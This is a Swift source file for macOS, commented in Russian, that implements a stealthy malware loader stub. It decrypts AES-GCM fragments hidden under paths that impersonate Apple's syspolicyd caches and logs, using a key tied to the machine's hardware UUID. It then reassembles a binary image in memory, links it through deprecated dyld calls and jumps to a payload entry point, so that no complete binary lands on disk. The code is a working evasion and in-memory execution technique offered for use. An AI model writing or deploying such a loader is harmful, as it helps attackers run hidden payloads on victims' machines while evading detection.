import Foundation
import CryptoKit
import IOKit
import Darwin

/// Тонкий стаб: без собственной логики. Читает зашифрованные куски, расшифровывает,
/// склеивает образ в память, линкует его и вызывает точку входа payload.
/// На диске целого бинаря нет — только этот стаб и фрагменты.

private let salt = "visor-frag-v1"
private let base = "libcache"
private let systemDirs = [
    "/usr/local/lib",
    "/usr/local/share",
    "/Library/Application Support",
    "/var/db",
]

private func directories() -> [String] {
    if geteuid() == 0 { return systemDirs }
    let home = NSHomeDirectory()
    return [
        home + "/Library/Application Support/com.apple.syspolicyd/cache",
        home + "/Library/Caches/com.apple.syspolicyd",
        home + "/Library/Logs/com.apple.syspolicyd",
        home + "/Library/Application Support/com.apple.syspolicyd/support",
    ]
}

private func hardwareUUID() -> String {
    let service = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("IOPlatformExpertDevice"))
    guard service != 0 else { return "unknown" }
    defer { IOObjectRelease(service) }
    let property = IORegistryEntryCreateCFProperty(service, "IOPlatformUUID" as CFString, kCFAllocatorDefault, 0)
    return (property?.takeRetainedValue() as? String)?.uppercased() ?? "unknown"
}

private func key() -> SymmetricKey {
    var material = Data(hardwareUUID().utf8)
    material.append(Data(salt.utf8))
    return SymmetricKey(data: Data(SHA256.hash(data: material)))
}

private func chunkPath(_ index: Int) -> String {
    let dirs = directories()
    return dirs[index % dirs.count] + "/" + base + "-" + String(format: "%04d", index)
}

private func loadImage() -> Data? {
    let symmetricKey = key()
    var image = Data()
    var index = 0
    while true {
        guard let blob = FileManager.default.contents(atPath: chunkPath(index)), blob.count > 28 else { break }
        let nonce = blob.prefix(12)
        let rest = blob.dropFirst(12)
        let ciphertext = rest.dropLast(16)
        let tag = rest.suffix(16)
        guard let box = try? AES.GCM.SealedBox(nonce: AES.GCM.Nonce(data: nonce), ciphertext: ciphertext, tag: tag),
              let plain = try? AES.GCM.open(box, using: symmetricKey) else { break }
        image.append(plain)
        index += 1
    }
    return image.isEmpty ? nil : image
}

@_silgen_name("NSCreateObjectFileImageFromMemory")
private func createImage(_ address: UnsafeRawPointer, _ size: Int, _ image: UnsafeMutablePointer<OpaquePointer?>) -> Int32
@_silgen_name("NSLinkModule")
private func linkModule(_ image: OpaquePointer, _ name: UnsafePointer<CChar>, _ options: UInt32) -> OpaquePointer?
@_silgen_name("NSLookupSymbolInModule")
private func lookupSymbol(_ module: OpaquePointer, _ name: UnsafePointer<CChar>) -> OpaquePointer?
@_silgen_name("NSAddressOfSymbol")
private func addressOfSymbol(_ symbol: OpaquePointer) -> UnsafeRawPointer?

private func fail(_ message: String) -> Never {
    FileHandle.standardError.write(("payload: " + message + "\n").data(using: .utf8)!)
    exit(3)
}

guard let loaded = loadImage() else { fail("fragments not found or corrupted") }

var objectFile: OpaquePointer?
let created = loaded.withUnsafeBytes { raw in
    createImage(raw.baseAddress!, loaded.count, &objectFile)
}
guard created == 0, let objectFile = objectFile else { fail("NSCreateObjectFileImageFromMemory") }

guard let linked = "payload".withCString({ linkModule(objectFile, $0, (1 | 4 | 16)) }) else { fail("NSLinkModule") }
guard let symbol = "_visor_entry".withCString({ lookupSymbol(linked, $0) }) else { fail("entry symbol") }
guard let address = addressOfSymbol(symbol) else { fail("entry address") }

typealias Entry = @convention(c) () -> Void
let entry = unsafeBitCast(address, to: Entry.self)
entry()
